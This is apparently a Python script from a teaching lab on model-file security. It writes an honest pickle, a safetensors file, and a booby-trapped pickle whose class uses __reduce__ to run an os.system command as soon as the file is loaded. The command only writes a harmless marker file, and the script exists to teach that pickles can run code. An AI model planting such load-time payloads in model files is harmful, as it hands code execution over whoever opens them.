"""Lab 3.6: build one honest and one booby-trapped "model" file.

The malicious file runs a harmless command (writes a marker file) the moment
anyone loads it with pickle. Never change the command to anything harmful.
"""
import os
import pickle

import numpy as np
from safetensors.numpy import save_file

os.makedirs("models", exist_ok=True)

weights = {"layer1": np.random.rand(4, 4).astype("float32"),
           "bias1": np.zeros(4, dtype="float32")}

# 1. An honest pickle: just numbers
with open("models/honest_model.pkl", "wb") as f:
    pickle.dump(weights, f)


# 2. A booby-trapped pickle: pickle stores "how to rebuild this object",
#    and __reduce__ lets the author say "rebuild me by calling os.system".
class Trap:
    def __reduce__(self):
        return (os.system, ("echo 'model loaded: code ran' > /tmp/lab3_6_pwned.txt",))


with open("models/evil_model.pkl", "wb") as f:
    pickle.dump({"weights": weights, "surprise": Trap()}, f)

# 3. The same weights in safetensors format: data only, no code
save_file(weights, "models/honest_model.safetensors")

for name in sorted(os.listdir("models")):
    print(f"{name:32s} {os.path.getsize('models/' + name):6d} bytes")
